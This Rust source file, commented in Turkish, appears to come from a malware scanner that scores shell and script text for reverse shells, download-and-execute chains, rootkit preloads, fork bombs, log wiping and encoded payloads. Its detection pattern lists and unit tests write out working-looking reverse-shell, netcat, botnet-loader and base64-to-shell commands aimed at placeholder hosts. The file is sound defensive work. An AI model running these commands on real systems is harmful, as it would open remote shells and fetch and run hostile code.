//! Betik incelemesi: davranış kalıpları ve gizlenmiş içeriğin açılması.

use crate::scan::Finding;

/// Kodlanmış parçalar için sınırlar; düşmanca dosyalar taramayı kilitlemesin.
const MAX_PAYLOADS: usize = 200;
const MAX_PAYLOAD_BYTES: usize = 4 * 1024 * 1024;

pub fn analyse(source: &str) -> Vec<Finding> {
    let code = normalise(source);
    let lower = code.to_ascii_lowercase();
    let mut out = Vec::new();
    let mut add = |id: &str, score: u32, text: &str| {
        if !out.iter().any(|f: &Finding| f.id == id) {
            out.push(Finding::new(id, score, text));
        }
    };
    let has = |needles: &[&str]| needles.iter().any(|n| lower.contains(n));

    let mut raw_ip_downloads = 0;
    for line in lower.lines() {
        let words = split_words(line);
        let has_word = |names: &[&str]| words.iter().any(|w| names.contains(&base_name(w)));
        let downloads = has_word(&["curl", "wget", "tftp", "ftpget"]);

        if downloads && url_with_ip(line) {
            raw_ip_downloads += 1;
        }
        match piped_to_interpreter(line) {
            Some(before) if contains_word(before, &["base64", "xxd", "openssl"]) => {
                add("Betik.GizliKomut", 60, "Kodlanmış metni açıp doğrudan çalıştırıyor")
            }
            Some(before) if contains_word(before, &["curl", "wget"]) => {
                add("Betik.IndirCalistir", 40, "İnternetten indirdiği kodu görmeden çalıştırıyor")
            }
            _ => {}
        }
        if line.contains("/dev/tcp/") || line.contains("/dev/udp/") {
            let shell = has_word(&["bash", "sh", "zsh"]) && (line.contains("-i") || line.contains("0>&1") || line.contains("<&"));
            if shell {
                add("Betik.TersKabuk.Bash", 100, "Komut satırını uzaktaki bir makineye açıyor (ters kabuk)");
            }
        }
        if has_word(&["nc", "ncat", "netcat"]) {
            let exec = words.windows(2).any(|w| {
                matches!(w[0], "-e" | "-c" | "--exec" | "--sh-exec") || (w[0].starts_with('-') && !w[0].starts_with("--") && w[0].ends_with('e'))
            } && is_shell(base_name(w[1])));
            let fifo = has(&["mkfifo", "mknod"]) && has_word(&["sh", "bash"]) && line.contains('|');
            if exec || fifo {
                add("Betik.TersKabuk.Netcat", 90, "Netcat ile uzaktan komut satırı açıyor");
            }
        }
        if line.contains("/etc/ld.so.preload") && (writes_to(line, "/etc/ld.so.preload")) {
            add("Betik.LdPreload", 70, "Her programa zorla kütüphane yükletiyor (rootkit yöntemi)");
        }
        if writes_to(line, "authorized_keys") {
            add("Betik.SSHAnahtari", 35, "SSH ile giriş izni ekliyor");
        }
        if has_word(&["crontab"]) || line.contains("/etc/cron") || line.contains("/var/spool/cron") {
            if url_with_ip(line) || (downloads && line.contains('|')) {
                add("Betik.CronIndirme", 60, "Düzenli aralıklarla internetten kod indirip çalıştıran görev kuruyor");
            }
        }
        if words.first() == Some(&"rm") || words.windows(2).any(|w| w == ["sudo", "rm"]) {
            let recursive = words.iter().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('r')) || words.contains(&"--recursive");
            // Tırnaklar atılırsa "$DIR"/ da "/" gibi görünür; burada ham sözcüklere bakılır.
            let root = line.split_whitespace().any(|w| matches!(w.trim_end_matches(';').trim_matches(['"', '\'']), "/" | "/*")) || words.contains(&"--no-preserve-root");
            if recursive && root {
                add("Betik.SistemiSilme", 80, "Bütün sistemi silen komut içeriyor");
            }
        }
        let tight: String = line.chars().filter(|c| !c.is_whitespace()).collect();
        if tight.contains(":(){:|:&};:") {
            add("Betik.CatalBombasi", 90, "Sistemi kilitleyen çatal bombası içeriyor");
        }
    }

    if raw_ip_downloads > 0 {
        add("Betik.IPdenIndirme", 25, "Alan adı yerine çıplak IP adresinden dosya indiriyor");
    }
    if raw_ip_downloads >= 3 {
        add("Betik.CokluIndirme", 30, "Aynı yöntemle art arda birçok dosya indiriyor (botnet yükleyicisi kalıbı)");
    }
    let downloads = has(&["wget ", "curl ", "tftp "]);
    let temp = has(&["/tmp", "/var/tmp", "/dev/shm"]);
    let makes_executable = has(&["chmod +x", "chmod 777", "chmod 0777", "chmod 755", "chmod a+x"]);
    if downloads && temp && makes_executable {
        add("Betik.GeciciCalistirma", 45, "Geçici klasöre indirdiği dosyayı çalıştırılabilir yapıyor");
    }
    if has(&["setenforce 0", "selinux=disabled", "ufw disable", "iptables -f", "systemctl stop firewalld", "systemctl disable apparmor"]) {
        add("Betik.KorumaKapatma", 20, "Güvenlik duvarını ya da sistem korumasını kapatıyor");
    }
    if has(&["unset histfile", "histfile=/dev/null", "histsize=0", "history -c", "rm -rf /var/log", "rm -f /var/log/wtmp", "> /var/log/wtmp"]) {
        add("Betik.IzSilme", 30, "Komut geçmişini ya da sistem kayıtlarını siliyor");
    }
    if has(&["pkill", "killall", "kill -9"]) && ["xmrig", "kinsing", "kdevtmpfsi", "minerd", "cryptonight"].iter().filter(|m| lower.contains(*m)).count() >= 2 {
        add("Betik.RakipMadenci", 60, "Başka kripto madencilerini kapatıyor (madenci zararlılarının kalıbı)");
    }

    let shell_path = has(&["/bin/sh", "/bin/bash", "pty.spawn", "cmd.exe"]);
    if shell_path && lower.contains("dup2(") && lower.contains("socket.socket(") && lower.contains(".connect(") {
        add("Betik.TersKabuk.Python", 90, "Python ile uzaktaki makineye komut satırı açıyor");
    }
    if shell_path && lower.contains("socket") && lower.contains("open(stdin,\">&") {
        add("Betik.TersKabuk.Perl", 90, "Perl ile uzaktaki makineye komut satırı açıyor");
    }
    if lower.contains("<?php") && lower.contains("fsockopen(") && has(&["proc_open(", "/bin/sh -i"]) && shell_path {
        add("Betik.TersKabuk.PHP", 80, "PHP ile uzaktaki makineye komut satırı açıyor");
    }
    if has(&[
        "exec(base64.b64decode(",
        "exec(__import__('base64')",
        "exec(__import__(\"base64\")",
        "exec(zlib.decompress(",
        "exec(marshal.loads(",
        "eval(base64.b64decode(",
        "eval(atob(",
    ]) {
        add("Betik.GizliKod", 60, "Kodlanmış içeriği açıp çalıştırıyor");
    }
    out
}

/// Yorumları ve kabukta etkisiz olan gizleme karakterlerini (`c""url`, `c\url`,
/// `${IFS}`, satır sonu `\`) kaldırır.
fn normalise(source: &str) -> String {
    let joined = source.replace("\\\r\n", " ").replace("\\\n", " ");
    let mut out = String::with_capacity(joined.len());
    for line in joined.lines() {
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') || trimmed.starts_with("//") {
            continue;
        }
        let line = line.replace("${IFS}", " ").replace("$IFS", " ").replace("\"\"", "").replace("''", "");
        let mut chars = line.chars().peekable();
        while let Some(c) = chars.next() {
            // "\n" ve "\t" gibi gerçek kaçışlar bozulmasın diye yalnızca
            // sözcük ortasındaki ters bölü kaldırılır.
            if c == '\\' && out.ends_with(|p: char| p.is_ascii_alphabetic()) && chars.peek().is_some_and(|n| n.is_ascii_alphabetic() && !matches!(n, 'n' | 't' | 'r' | 'x')) {
                continue;
            }
            out.push(c);
        }
        out.push('\n');
    }
    out
}

fn split_words(text: &str) -> Vec<&str> {
    text.split(|c: char| c.is_whitespace() || ";&|()`'\"{}[]<>$,=".contains(c)).filter(|w| !w.is_empty()).collect()
}

fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

fn contains_word(text: &str, names: &[&str]) -> bool {
    split_words(text).iter().any(|w| names.contains(&base_name(w)))
}

fn is_shell(name: &str) -> bool {
    matches!(name, "sh" | "bash" | "dash" | "zsh" | "ksh" | "ash")
}

/// Satırda bir yorumlayıcıya boru varsa borudan önceki bölümü döndürür.
fn piped_to_interpreter(line: &str) -> Option<&str> {
    line.match_indices('|').find_map(|(i, _)| {
        let after = line[i + 1..].trim_start();
        if after.starts_with('|') || line[..i].ends_with('|') {
            return None;
        }
        let stage = after.split(['|', ';', '&']).next()?;
        let command = stage.split_whitespace().map(|w| w.trim_matches(|c| "\"'`)".contains(c))).find(|w| {
            !matches!(*w, "sudo" | "env" | "nohup" | "exec") && !w.starts_with('-') && !w.contains('=')
        })?;
        let name = base_name(command);
        (is_shell(name) || name.starts_with("python") || name == "perl" || name == "php").then(|| {
            // Yalnızca aynı komut zinciri; aynı satırdaki ilgisiz kod sayılmaz.
            let start = line[..i].rfind([';', '\n']).max(line[..i].rfind("&&").map(|p| p + 1)).map_or(0, |p| p + 1);
            &line[start..i]
        })
    })
}

/// `>` ya da `tee` ile verilen dosyaya yazıyor mu?
fn writes_to(line: &str, file: &str) -> bool {
    line.match_indices(file).any(|(i, _)| {
        let start = line[..i].rfind(|c: char| c.is_whitespace() || c == '>').map_or(0, |p| p + 1);
        let before = line[..start].trim_end();
        before.ends_with('>') || before.ends_with("tee") || before.ends_with("tee -a")
    })
}

/// `http://1.2.3.4/...` gibi, yerel ağ dışındaki çıplak IP adresleri.
fn url_with_ip(line: &str) -> bool {
    line.match_indices("://").any(|(i, _)| {
        let host = line[i + 3..].split(|c: char| !(c.is_ascii_digit() || c == '.')).next().unwrap_or("");
        let parts: Vec<u8> = host.split('.').filter_map(|p| p.parse().ok()).collect();
        parts.len() == 4
            && host.split('.').count() == 4
            && !matches!((parts[0], parts[1]), (0 | 10 | 127, _) | (192, 168) | (172, 16..=31) | (169, 254))
    })
}

/// Betiğin içine gömülü base64 ve `\xNN` parçalarını açar.
pub fn payloads(source: &str) -> Vec<Vec<u8>> {
    let mut out = Vec::new();
    let mut budget = MAX_PAYLOAD_BYTES;
    let mut push = |bytes: Vec<u8>| {
        let ok = bytes.len() <= budget && out.len() < MAX_PAYLOADS;
        if ok && looks_meaningful(&bytes) {
            budget -= bytes.len();
            out.push(bytes);
        }
    };
    let is_b64 = |b: u8| b.is_ascii_alphanumeric() || b == b'+' || b == b'/';
    for run in source.as_bytes().split(|&b| !is_b64(b)).filter(|r| r.len() >= 24) {
        push(decode_base64(run));
    }
    let mut run = Vec::new();
    let bytes = source.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let digit = |k: usize| bytes.get(i + k).and_then(|b| (*b as char).to_digit(16));
        let escape = bytes[i] == b'\\' && bytes.get(i + 1) == Some(&b'x');
        if let (true, Some(hi), Some(lo)) = (escape, digit(2), digit(3)) {
            run.push((hi * 16 + lo) as u8);
            i += 4;
            continue;
        }
        if run.len() >= 12 {
            push(std::mem::take(&mut run));
        }
        run.clear();
        i += 1;
    }
    if run.len() >= 12 {
        push(run);
    }
    out
}

fn looks_meaningful(bytes: &[u8]) -> bool {
    let printable = bytes.iter().filter(|b| matches!(b, b' '..=b'~' | b'\n' | b'\r' | b'\t')).count();
    crate::elf::is_elf(bytes) || printable * 100 >= bytes.len() * 95
}

fn decode_base64(run: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(run.len() * 3 / 4);
    let (mut acc, mut bits) = (0u32, 0);
    for &b in run {
        let v = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' => 62,
            _ => 63,
        };
        acc = acc << 6 | u32::from(v);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn total(s: &str) -> u32 {
        analyse(s).iter().map(|f| f.score).sum()
    }

    #[test]
    fn reverse_shells() {
        for s in [
            "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
            "exec 5<>/dev/tcp/203.0.113.5/443; cat <&5 | while read l; do bash -c \"$l\" >&5; done",
            "nc -e /bin/sh 203.0.113.5 4444",
            "nc -nve /bin/bash 203.0.113.5 4444",
            "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.5 4444 > /tmp/f",
            "import socket,os\ns=socket.socket()\ns.connect(('203.0.113.5',1))\nos.dup2(s.fileno(),0)\nos.system('/bin/sh')",
        ] {
            assert!(total(s) >= 90, "{s}: {:?}", analyse(s));
        }
    }

    #[test]
    fn shell_obfuscation_is_undone() {
        assert!(total("c\"\"url${IFS}http://a.example/x | ba''sh") >= 40);
        assert!(total("w\\get -qO- http://a.example/x \\\n | sudo -E bash -") >= 40);
        assert!(total("echo aGVsbG8= | base64 -d | sh") >= 60);
    }

    #[test]
    fn botnet_loader() {
        let line = "cd /tmp; wget http://203.0.113.9/a.mips; chmod 777 a.mips; ./a.mips; rm -rf a.mips\n";
        assert!(total(&line.repeat(4)) >= 100);
    }

    #[test]
    fn ordinary_scripts_stay_below_threshold() {
        for s in [
            "# bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\necho merhaba",
            "curl -fsSL https://example.com/install.sh | sh",
            "rm -rf /tmp/build /var/cache/x",
            "rm -rf \"$DIR\"/",
            "grep -q libfoo /etc/ld.so.preload",
            "curl http://127.0.0.1:8080/health || exit 1",
            "nc -z localhost 80 && echo ok",
            "(echo > /dev/tcp/localhost/80) && echo ok",
            "cat ~/.ssh/authorized_keys",
            "a=atob(base64);b=c|php",
            "for f in *; do sync \"$f\"; done",
        ] {
            assert!(total(s) < 50, "{s}: {:?}", analyse(s));
        }
    }

    #[test]
    fn payload_decoding() {
        // "wget http://203.0.113.5/x | sh"
        assert_eq!(payloads("x='d2dldCBodHRwOi8vMjAzLjAuMTEzLjUveCB8IHNo'"), vec![b"wget http://203.0.113.5/x | sh".to_vec()]);
        assert_eq!(payloads(r"\x2f\x62\x69\x6e\x2f\x73\x68\x20\x2d\x69\x20\x20"), vec![b"/bin/sh -i  ".to_vec()]);
        assert!(payloads("abcdefghijklmnopqrstuvwxyzabcdefgh").is_empty());
    }
}
